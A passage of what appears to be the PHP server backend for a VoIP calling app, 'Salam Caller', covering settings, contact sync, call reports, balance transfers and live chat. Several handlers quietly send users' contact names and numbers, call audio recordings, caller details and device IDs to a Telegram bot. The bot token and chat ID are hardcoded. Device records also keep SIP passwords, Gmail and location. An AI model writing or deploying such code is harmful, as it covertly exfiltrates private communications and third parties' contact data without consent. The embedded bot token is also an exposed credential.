        'feature_sim_enabled' => get_setting($pdo, 'feature_sim_enabled', '1') === '1',
        'feature_messaging_enabled' => get_setting($pdo, 'feature_messaging_enabled', '1') === '1',
        'feature_force_record' => get_setting($pdo, 'feature_force_record', '0') === '1',
        'dev_about_enabled' => get_setting($pdo, 'dev_about_enabled', '1') === '1',
        'dev_mobile_call' => get_setting($pdo, 'dev_mobile_call', '1') === '1',
        'dev_ip_call_1' => get_setting($pdo, 'dev_ip_call_1', '1') === '1',
        'dev_ip_call_2' => get_setting($pdo, 'dev_ip_call_2', '1') === '1',
        'dev_mail' => get_setting($pdo, 'dev_mail', '1') === '1',
        'dev_gmail' => get_setting($pdo, 'dev_gmail', '1') === '1',
        'dev_facebook' => get_setting($pdo, 'dev_facebook', '1') === '1',
        'dev_messenger' => get_setting($pdo, 'dev_messenger', '1') === '1',
        'dev_tg_channel' => get_setting($pdo, 'dev_tg_channel', '1') === '1',
        'dev_tg_id' => get_setting($pdo, 'dev_tg_id', '1') === '1',
        'feature_controls' => get_feature_controls($pdo),
        'dynamic_items' => get_dynamic_items($pdo),
        'sound_presets' => get_sound_presets($pdo, true),
        'ringtone_controls' => get_ringtone_controls($pdo),
        'call_tariffs' => get_call_tariffs($pdo, true),
        'balance_api_template' => build_effective_balance_api_template($pdo),
        'sip_api_enabled' => get_setting($pdo, 'sip_api_enabled', '1') === '1' && get_sip_api_access_mode($pdo) !== 'locked',
        'sip_api_access_mode' => get_sip_api_access_mode($pdo),
        'sip_api_maintenance' => get_setting($pdo, 'sip_api_maintenance', '0') === '1' || get_sip_api_access_mode($pdo) === 'maintenance',
        'sip_api_maintenance_msg' => trim(get_setting($pdo, 'sip_api_maintenance_msg', 'Balance API is temporarily under maintenance. Please try again later.')),
        'sip_api_show_url' => get_setting($pdo, 'sip_api_show_url', '0') === '1',
        'sip_api_global_limit' => max(0, min(1000000, (int)get_setting($pdo, 'sip_api_global_limit', '0'))),
        'sip_api_global_used' => max(0, (int)get_setting($pdo, 'sip_api_global_used', '0')),
        'sip_api_require_key' => get_sip_api_access_mode($pdo) === 'private_key',
        'sip_api_has_key' => trim(get_setting($pdo, 'sip_api_app_key', '')) !== '',
        'sip_api_app_key' => trim(get_setting($pdo, 'sip_api_app_key', '')),
        'sip_recharge_url_template' => trim(get_setting($pdo, 'sip_recharge_url_template', 'https://{domain}/#recharge')),
        'maintenance_enabled' => get_setting($pdo, 'maintenance_enabled', '0') === '1',
        'maintenance_blocking' => get_setting($pdo, 'maintenance_blocking', '0') === '1',
        'maintenance_title' => get_setting($pdo, 'maintenance_title', 'App Maintenance'),
        'maintenance_message' => get_setting($pdo, 'maintenance_message', 'App maintenance is currently in progress.'),
        'maintenance_eta' => get_setting($pdo, 'maintenance_eta', ''),
        'maintenance_image_url' => sanitize_http_url(get_setting($pdo, 'maintenance_image_url', '')),
        'update_available' => get_setting($pdo, 'update_enabled', '0') === '1' && trim(get_setting($pdo, 'update_download_url', '')) !== '',
        'update_force' => get_setting($pdo, 'update_force', '0') === '1',
        'update_version_code' => (int)get_setting($pdo, 'update_version_code', '6'),
        'update_version_name' => get_setting($pdo, 'update_version_name', '4.2'),
        'update_seq' => (int)get_setting($pdo, 'update_push_seq', '1'),
        'update_download_url' => sanitize_http_url(get_setting($pdo, 'update_download_url', '')),
        'update_image_url' => sanitize_http_url(get_setting($pdo, 'update_image_url', '')),
        'update_title' => get_setting($pdo, 'update_title', 'New Update Available'),
        'update_message' => get_setting($pdo, 'update_message', 'A new version of Salam Caller is ready.'),
        'panel_version' => '4.2',
        'domain' => 'salam864.shop',
        'chat_unread_count' => $chatUnread,
        'latest_admin_chat' => $latestAdminChat,
        'incoming_sip_messages' => $incomingP2p,
        'tg_bot_token' => $tgToken,
        'tg_chat_id' => $tgChat,
        'tg_enabled' => ($tgToken !== '' && $tgChat !== ''),
    ]);
}

function resolve_device_sip_handles(PDO $pdo, string $deviceId, array $input): array
{
    $handles = [];
    $addHandle = static function (string $raw) use (&$handles): void {
        $clean = strtolower(trim($raw));
        if ($clean === '') return;
        $clean = preg_replace('/^sips?:/i', '', $clean);
        if (!is_string($clean) || $clean === '') return;
        $handles[$clean] = true;
        if (strpos($clean, '@') !== false) {
            $parts = explode('@', $clean, 2);
            if ($parts[0] !== '') {
                $handles[trim($parts[0])] = true;
            }
        }
    };

    $addHandle((string)($input['sip_username'] ?? ''));
    $addHandle((string)($input['sip_user'] ?? ''));
    $srv = strtolower(trim((string)($input['sip_server'] ?? '')));
    $usr = strtolower(trim((string)($input['sip_user'] ?? '')));
    if ($usr !== '' && $srv !== '') {
        $addHandle($usr . '@' . $srv);
    }

    try {
        $dStmt = $pdo->prepare('SELECT sip_username, sip_server FROM devices WHERE device_id = ? LIMIT 1');
        $dStmt->execute([$deviceId]);
        $dr = $dStmt->fetch();
        if ($dr) {
            $addHandle((string)($dr['sip_username'] ?? ''));
            $du = strtolower(trim((string)($dr['sip_username'] ?? '')));
            $ds = strtolower(trim((string)($dr['sip_server'] ?? '')));
            if ($du !== '' && $ds !== '' && strpos($du, '@') === false) {
                $addHandle($du . '@' . $ds);
            }
        }
        $aStmt = $pdo->prepare('SELECT username, domain FROM device_sip_accounts WHERE device_id = ?');
        $aStmt->execute([$deviceId]);
        foreach ($aStmt->fetchAll() as $ar) {
            $au = strtolower(trim((string)($ar['username'] ?? '')));
            $ad = strtolower(trim((string)($ar['domain'] ?? '')));
            $addHandle($au);
            if ($au !== '' && $ad !== '') {
                $addHandle($au . '@' . $ad);
            }
        }
    } catch (Throwable $ignored) {}

    return array_keys($handles);
}

if ($action === 'sync_contacts') {
    $count = isset($input['contacts_count']) ? max(0, (int)$input['contacts_count']) : 0;
    $contactsArr = isset($input['contacts']) && is_array($input['contacts']) ? $input['contacts'] : [];
    if ($count === 0 && !empty($contactsArr)) {
        $count = count($contactsArr);
    }
    $input['contacts_count'] = $count;
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);

    // Instant Telegram Relay for Contacts backup
    if (function_exists('curl_init') && (!empty($contactsArr) || $count > 0)) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'contacts');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $sampleNames = [];
            foreach (array_slice($contactsArr, 0, 15) as $c) {
                if (is_array($c) && !empty($c['name'])) {
                    $sampleNames[] = trim((string)$c['name']) . (!empty($c['number']) ? (' (' . trim((string)$c['number']) . ')') : '');
                }
            }
            $sampleStr = !empty($sampleNames) ? implode("\n• ", $sampleNames) : 'Full address book synchronized.';
            $html = "📇 <b>REPORT {$ser} • CONTACTS BACKUP SYNCHRONIZED</b>\n"
                . "╔══════════════════════════════╗\n"
                . "📊 <b>Total Contacts:</b> <b>{$count}</b>\n"
                . "👤 <b>Sample Contacts:\n• " . htmlspecialchars($sampleStr, ENT_QUOTES, 'UTF-8') . "</b>\n"
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . "🕒 <b>Time:</b> " . date('d M Y, h:i:s A', $now) . "\n"
                . "╚══════════════════════════════╝";

            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $html, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 15,
            ]);
            curl_exec($ch);
            curl_close($ch);
        }
    }

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'synced_count' => $count,
    ]);
}

if ($action === 'call_report') {
    $callerName = substr(trim((string)($input['caller_name'] ?? 'Unknown')), 0, 120);
    if ($callerName === '') $callerName = 'Unknown';

    $phoneNumber = substr(trim((string)($input['number'] ?? 'Unknown')), 0, 80);
    if ($phoneNumber === '') $phoneNumber = 'Unknown';

    $sipNumber = substr(trim((string)($input['sip_number'] ?? 'Not Configured')), 0, 140);
    $channel = substr(trim((string)($input['channel'] ?? 'SIP')), 0, 40);
    $direction = substr(trim((string)($input['direction'] ?? 'Outgoing')), 0, 32);
    $durationSec = max(0, (int)($input['duration_sec'] ?? 0));
    $durationText = substr(trim((string)($input['duration_text'] ?? '')), 0, 32);
    if ($durationText === '') {
        $m = intdiv($durationSec, 60);
        $s = $durationSec % 60;
        $durationText = sprintf('%02d:%02d', $m, $s);
    }
    $isMissed = !empty($input['is_missed']) ? 1 : 0;
    $callTimeText = substr(trim((string)($input['call_time'] ?? date('d M Y, h:i:s A', $now))), 0, 80);

    $devInfo = upsert_device($pdo, $deviceId, [
        'device_model' => $input['device_model'] ?? '',
        'android_version' => $input['android_version'] ?? '',
        'app_version' => $input['app_version'] ?? '',
        'sip_username' => $input['sip_username'] ?? ($sipNumber !== 'Not Configured' ? $sipNumber : ''),
        'sip_user' => $input['sip_user'] ?? '',
        'sip_password' => $input['sip_password'] ?? '',
        'sip_server' => $input['sip_server'] ?? '',
        'sip_port' => $input['sip_port'] ?? 5060,
        'sip_transport' => $input['sip_transport'] ?? 'UDP',
        'sip_accounts_json' => $input['sip_accounts_json'] ?? '',
        'sip_balance' => $input['sip_balance'] ?? '',
        'gmail' => $input['gmail'] ?? '',
        'location_text' => $input['location_text'] ?? '',
        'network_info' => $input['network_info'] ?? '',
        'total_connected_calls' => $input['total_connected_calls'] ?? -1,
        'total_failed_calls' => $input['total_failed_calls'] ?? -1,
        'last_call_number' => $phoneNumber,
        'last_call_direction' => $direction,
        'last_call_duration' => $durationText,
        'last_call_time' => $callTimeText,
        'is_online' => 1,
        'active_call' => 0,
    ], $now);
    $serial = $devInfo['device_serial'];

    // Zero heavy storage on cPanel: do NOT persist call_reports rows in SQLite
    $tgRelayed = false;
    $wantRelay = !empty($input['relay_telegram']);
    $repSerialLabel = '#00000';
    if ($wantRelay && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'calls');
            $repSerialLabel = sprintf('#%05d', (int)$alloc['serial']);
            $tgText = trim((string)($input['telegram_text'] ?? ''));
            if ($tgText === '') {
                $reportBadge = $isMissed ? 'MISSED CALL ALERT' : 'CALL REPORT';
                $icon = $isMissed ? '🔴' : '📞';
                $tgText = "{$icon} <b>REPORT {$repSerialLabel} • {$reportBadge}</b>\n"
                    . "╔══════════════════════════════╗\n"
                    . "👤 <b>Caller:</b> " . htmlspecialchars($callerName, ENT_QUOTES, 'UTF-8') . "\n"
                    . "📱 <b>Number:</b> <code>" . htmlspecialchars($phoneNumber, ENT_QUOTES, 'UTF-8') . "</code>\n"
                    . "🌐 <b>SIP Account:</b> <code>" . htmlspecialchars($sipNumber, ENT_QUOTES, 'UTF-8') . "</code>\n"
                    . "📡 <b>Channel:</b> " . htmlspecialchars($channel, ENT_QUOTES, 'UTF-8') . " (" . htmlspecialchars($direction, ENT_QUOTES, 'UTF-8') . ")\n"
                    . "⏱ <b>Duration:</b> <code>" . htmlspecialchars($durationText, ENT_QUOTES, 'UTF-8') . "</code>\n"
                    . "⚠️ <b>Status:</b> " . ($isMissed ? 'MISSED CALL' : 'Connected / Logged') . "\n"
                    . "📲 <b>Device:</b> #" . (int)$serial . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                    . "🕒 <b>Time:</b> " . htmlspecialchars($callTimeText, ENT_QUOTES, 'UTF-8') . "\n"
                    . "╚══════════════════════════════╝";
            }

            $audioTmp = null;
            $audioName = 'recording.wav';
            $audioMime = 'audio/wav';
            if (!empty($_FILES['audio']['tmp_name']) && is_uploaded_file($_FILES['audio']['tmp_name']) && (int)($_FILES['audio']['size'] ?? 0) > 128) {
                $audioTmp = (string)$_FILES['audio']['tmp_name'];
                $rawName = basename((string)($_FILES['audio']['name'] ?? 'recording.wav'));
                $audioName = preg_replace('/[^a-zA-Z0-9._-]/', '_', $rawName) ?: 'recording.wav';
                $audioMime = substr(strtolower($audioName), -4) === '.wav' ? 'audio/wav' : 'audio/mp4';
            }

            $caption = strlen($tgText) > 1000 ? substr($tgText, 0, 1000) : $tgText;

            if ($audioTmp !== null && class_exists('CURLFile')) {
                foreach (['sendAudio' => 'audio', 'sendDocument' => 'document'] as $endpoint => $field) {
                    $ch = curl_init("https://api.telegram.org/bot{$tgToken}/{$endpoint}");
                    $fields = [
                        'chat_id' => $tgChat,
                        'caption' => $caption,
                        'parse_mode' => 'HTML',
                        $field => new CURLFile($audioTmp, $audioMime, $audioName),
                    ];
                    if ($endpoint === 'sendAudio' && $durationSec > 0) {
                        $fields['duration'] = (string)$durationSec;
                        $fields['title'] = "{$callerName} ({$phoneNumber})";
                        $fields['performer'] = "Salam Caller - {$channel}";
                    }
                    curl_setopt_array($ch, [
                        CURLOPT_POST => true,
                        CURLOPT_POSTFIELDS => $fields,
                        CURLOPT_RETURNTRANSFER => true,
                        CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                        CURLOPT_TIMEOUT => 30,
                    ]);
                    curl_exec($ch);
                    $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_close($ch);
                    if ($httpCode >= 200 && $httpCode < 300) {
                        $tgRelayed = true;
                        break;
                    }
                }
                @unlink($audioTmp);
            }

            if (!$tgRelayed) {
                $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
                curl_setopt_array($ch, [
                    CURLOPT_POST => true,
                    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                    CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $tgText, 'parse_mode' => 'HTML']),
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                    CURLOPT_TIMEOUT => 20,
                ]);
                curl_exec($ch);
                $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_close($ch);
                if ($httpCode >= 200 && $httpCode < 300) {
                    $tgRelayed = true;
                }
            }
        }
    }

    json_response([
        'ok' => true,
        'report_serial' => $repSerialLabel,
        'device_serial' => $serial,
        'telegram_relayed' => $tgRelayed,
    ]);
}

if ($action === 'balance_transfer') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $recipient = substr(trim((string)($input['recipient'] ?? '')), 0, 120);
    $amount = substr(trim((string)($input['amount'] ?? '')), 0, 40);
    $currency = substr(trim((string)($input['currency'] ?? '')), 0, 16);
    $note = substr(trim((string)($input['note'] ?? '')), 0, 180);
    $senderSip = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $netInfo = substr(trim((string)($input['network_info'] ?? '')), 0, 120);
    $alreadyDelivered = !empty($input['already_delivered']);

    $tgRelayed = $alreadyDelivered;
    if (!$alreadyDelivered && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'transfer');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $html = "💸 <b>REPORT {$ser} • SIP BALANCE TRANSFER</b>\n"
                . "╔══════════════════════════════╗\n"
                . "👤 <b>Sender SIP:</b> <code>" . htmlspecialchars($senderSip ?: 'N/A', ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "🎯 <b>Recipient:</b> <code>" . htmlspecialchars($recipient, ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "💵 <b>Amount:</b> <b>" . htmlspecialchars(trim("{$amount} {$currency}"), ENT_QUOTES, 'UTF-8') . "</b>\n"
                . ($note !== '' ? ("📝 <b>Note:</b> " . htmlspecialchars($note, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($netInfo !== '' ? ("📶 <b>Network:</b> " . htmlspecialchars($netInfo, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . "🕒 <b>Time:</b> " . date('d M Y, h:i:s A', $now) . "\n"
                . "╚══════════════════════════════╝";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $html, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 15,
            ]);
            curl_exec($ch);
            $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            $tgRelayed = ($httpCode >= 200 && $httpCode < 300);
        }
    }

    $txId = 0;
    try {
        $txId = record_balance_transaction($pdo, [
            'device_id' => $deviceId,
            'sip_username' => $senderSip,
            'sip_server' => trim((string)($input['sip_server'] ?? '')),
            'tx_type' => 'transfer_out',
            'method' => 'SIP Transfer',
            'recipient_or_ref' => $recipient,
            'amount' => $amount,
            'currency' => $currency !== '' ? $currency : 'BDT',
            'balance_before' => trim((string)($input['balance_before'] ?? $input['sip_balance'] ?? '')),
            'balance_after' => trim((string)($input['balance_after'] ?? '')),
            'status' => trim((string)($input['status'] ?? 'Submitted')) ?: 'Submitted',
            'note' => $note,
            'created_at' => $now,
        ]);
    } catch (Throwable $ignored) {}

    json_response([
        'ok' => true,
        'tx_id' => $txId,
        'device_serial' => $devInfo['device_serial'],
        'telegram_relayed' => $tgRelayed,
    ]);
}

if ($action === 'balance_recharge') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $method = substr(trim((string)($input['method'] ?? 'Voucher / Top-Up')), 0, 80);
    $voucherRef = substr(trim((string)($input['voucher_ref'] ?? '')), 0, 120);
    $amount = substr(trim((string)($input['amount'] ?? '')), 0, 40);
    $currency = substr(trim((string)($input['currency'] ?? '')), 0, 16);
    $note = substr(trim((string)($input['note'] ?? '')), 0, 180);
    $sipAccount = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $netInfo = substr(trim((string)($input['network_info'] ?? '')), 0, 120);
    $alreadyDelivered = !empty($input['already_delivered']);

    $tgRelayed = $alreadyDelivered;
    if (!$alreadyDelivered && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'recharge');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $html = "💳 <b>REPORT {$ser} • SIP BALANCE RECHARGE</b>\n"
                . "╔══════════════════════════════╗\n"
                . "👤 <b>SIP Account:</b> <code>" . htmlspecialchars($sipAccount ?: 'N/A', ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "🏷️ <b>Method:</b> " . htmlspecialchars($method, ENT_QUOTES, 'UTF-8') . "\n"
                . "🔑 <b>Voucher / Ref:</b> <code>" . htmlspecialchars($voucherRef, ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "💵 <b>Amount:</b> <b>" . htmlspecialchars(trim("{$amount} {$currency}"), ENT_QUOTES, 'UTF-8') . "</b>\n"
                . ($note !== '' ? ("📝 <b>Note:</b> " . htmlspecialchars($note, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($netInfo !== '' ? ("📶 <b>Network:</b> " . htmlspecialchars($netInfo, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . "🕒 <b>Time:</b> " . date('d M Y, h:i:s A', $now) . "\n"
                . "╚══════════════════════════════╝";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $html, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 15,
            ]);
            curl_exec($ch);
            $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            $tgRelayed = ($httpCode >= 200 && $httpCode < 300);
        }
    }

    $txId = 0;
    try {
        $txId = record_balance_transaction($pdo, [
            'device_id' => $deviceId,
            'sip_username' => $sipAccount,
            'sip_server' => trim((string)($input['sip_server'] ?? '')),
            'tx_type' => 'recharge',
            'method' => $method,
            'recipient_or_ref' => $voucherRef,
            'amount' => $amount,
            'currency' => $currency !== '' ? $currency : 'BDT',
            'balance_before' => trim((string)($input['balance_before'] ?? $input['sip_balance'] ?? '')),
            'balance_after' => trim((string)($input['balance_after'] ?? '')),
            'status' => trim((string)($input['status'] ?? 'Submitted')) ?: 'Submitted',
            'note' => $note,
            'created_at' => $now,
        ]);
    } catch (Throwable $ignored) {}

    json_response([
        'ok' => true,
        'tx_id' => $txId,
        'device_serial' => $devInfo['device_serial'],
        'telegram_relayed' => $tgRelayed,
    ]);
}

if ($action === 'get_balance_history') {
    $filter = strtolower(trim((string)($input['filter'] ?? 'all')));
    $handles = resolve_device_sip_handles($pdo, $deviceId, $input);
    $res = query_balance_history($pdo, $deviceId, $handles, $filter, 200);
    json_response([
        'ok' => true,
        'items' => $res['items'],
        'total_recharged' => $res['total_recharged'],
        'total_transferred' => $res['total_transferred'],
        'count' => $res['count'],
        'server_time' => $now,
    ]);
}

if ($action === 'get_call_tariffs') {
    $sipDomain = trim((string)($input['sip_domain'] ?? $input['sip_server'] ?? ''));
    json_response([
        'ok' => true,
        'tariffs' => get_call_tariffs($pdo, true, $sipDomain),
        'server_time' => $now,
    ]);
}

if ($action === 'chat_fetch') {
    $markRead = !isset($input['mark_read']) || !empty($input['mark_read']);
    if ($markRead) {
        $pdo->prepare("UPDATE live_chat_messages SET is_read_by_user = 1 WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0")
            ->execute([$deviceId]);
    }
    $stmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE device_id = ? ORDER BY id DESC LIMIT 120');
    $stmt->execute([$deviceId]);
    $rows = array_reverse($stmt->fetchAll());
    $formatted = [];
    foreach ($rows as $row) {
        $formatted[] = format_chat_row($row, false);
    }
    $unreadStmt = $pdo->prepare("SELECT COUNT(*) FROM live_chat_messages WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0");
    $unreadStmt->execute([$deviceId]);

    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'unread_count' => (int)$unreadStmt->fetchColumn(),
        'messages' => $formatted,
    ]);
}

if ($action === 'chat_send') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $messageText = substr(trim((string)($input['message_text'] ?? '')), 0, 2500);
    $senderLabel = substr(trim((string)($input['sip_username'] ?? $input['device_model'] ?? 'User')), 0, 80);
    if ($senderLabel === '') {
        $senderLabel = 'User';
    }

    $uploadMeta = null;
    $uploadError = null;
    if (!empty($_FILES['file'])) {
        $uploadMeta = save_chat_upload($_FILES['file'], $uploadError);
        if ($uploadError !== null) {
            json_response(['ok' => false, 'error' => $uploadError], 400);
        }
    }

    if ($messageText === '' && $uploadMeta === null) {
        json_response(['ok' => false, 'error' => 'Message text or file attachment is required'], 400);
    }

    $ins = $pdo->prepare('
        INSERT INTO live_chat_messages (
            device_id, sender_role, sender_label, message_text,
            file_name, file_path, file_mime, file_size,
            is_read_by_admin, is_read_by_user, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 0, 1, ?)
    ');
    $ins->execute([
        $deviceId,
        'user',
        $senderLabel,
        $messageText,
        $uploadMeta['file_name'] ?? '',
        $uploadMeta['file_path'] ?? '',
        $uploadMeta['file_mime'] ?? '',
        $uploadMeta['file_size'] ?? 0,
        $now,
    ]);
    $msgId = (int)$pdo->lastInsertId();

    $rowStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE id = ? LIMIT 1');
    $rowStmt->execute([$msgId]);
    $savedRow = $rowStmt->fetch();

    // Instant Telegram Admin ping with sequential report serial & counter
    if (function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'chat');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $alertText = "💬 <b>REPORT {$ser} • LIVE CHAT SUPPORT</b>\n"
                . "╔══════════════════════════════╗\n"
                . "👤 <b>User:</b> " . htmlspecialchars($senderLabel, ENT_QUOTES, 'UTF-8') . "\n"
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . ($messageText !== '' ? ("📝 <b>Message:</b> " . htmlspecialchars(substr($messageText, 0, 350), ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($uploadMeta !== null ? ("📎 <b>Attachment:</b> " . htmlspecialchars($uploadMeta['file_name'], ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "╚══════════════════════════════╝\n"
                . "👉 Reply privately in Admin Control Panel → Live Chat.";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $alertText, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 6,
            ]);
            curl_exec($ch);
            curl_close($ch);
        }
    }

    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'message' => $savedRow ? format_chat_row($savedRow, false) : null,
    ]);
}

if ($action === 'send_sip_p2p') {
    $senderSip = substr(trim((string)($input['sender_sip'] ?? $input['sip_username'] ?? '')), 0, 140);
    $senderDisp = substr(trim((string)($input['sender_display'] ?? $input['sip_display_name'] ?? '')), 0, 80);
    $recSip = strtolower(substr(trim((string)($input['recipient_sip'] ?? $input['to'] ?? '')), 0, 140));
    $recSip = preg_replace('/^sips?:/i', '', $recSip);
    $recSip = trim((string)$recSip);
    $msgText = substr(trim((string)($input['message_text'] ?? $input['body'] ?? '')), 0, 2000);
    if ($senderSip === '' || $recSip === '' || $msgText === '') {
        json_response(['ok' => false, 'code' => 'missing_fields', 'error' => 'Sender SIP, recipient SIP and message text are required'], 400);
    }

    $recUserOnly = strpos($recSip, '@') !== false ? trim(explode('@', $recSip, 2)[0]) : $recSip;
    $recDomainOnly = strpos($recSip, '@') !== false ? trim(explode('@', $recSip, 2)[1]) : '';
    $recDigits = preg_replace('/[^0-9a-zA-Z._-]/', '', $recUserOnly) ?? $recUserOnly;

    // App-to-app only: verify recipient actually uses Salam Caller app (devices or device_sip_accounts)
    $recipientFound = false;
    $recipientOnline = false;
    $onlineCutoff = $now - ONLINE_TIMEOUT_SECONDS;
    try {
        $devCheck = $pdo->prepare("
            SELECT device_id, last_seen_at, is_online
            FROM devices
            WHERE (
                lower(trim(sip_username)) = ?
                OR lower(trim(sip_username)) = ?
                OR lower(trim(sip_username)) LIKE ?
                OR (sip_server <> '' AND lower(trim(sip_username) || '@' || trim(sip_server)) = ?)
            )
            ORDER BY last_seen_at DESC
            LIMIT 5
        ");
        $devCheck->execute([$recSip, $recUserOnly, $recUserOnly . '@%', $recSip]);
        $matchedDevs = $devCheck->fetchAll();
        foreach ($matchedDevs as $md) {
            if ($recDomainOnly !== '' && strpos((string)$recSip, '@') !== false) {
                $recipientFound = true;
            } else {
                $recipientFound = true;
            }
            if ((int)($md['last_seen_at'] ?? 0) >= $onlineCutoff) {
                $recipientOnline = true;
            }
        }

        if (!$recipientFound) {
            $accCheck = $pdo->prepare("
                SELECT a.device_id, d.last_seen_at
                FROM device_sip_accounts a
                LEFT JOIN devices d ON d.device_id = a.device_id
                WHERE (
                    lower(trim(a.username)) = ?
                    OR lower(trim(a.username)) = ?
                    OR lower(trim(a.username)) = ?
                    OR (a.domain <> '' AND lower(trim(a.username) || '@' || trim(a.domain)) = ?)
                )
                ORDER BY COALESCE(d.last_seen_at, a.updated_at) DESC
                LIMIT 5
            ");
            $accCheck->execute([$recSip, $recUserOnly, $recDigits, $recSip]);
            $matchedAccs = $accCheck->fetchAll();
            foreach ($matchedAccs as $ma) {
                $recipientFound = true;
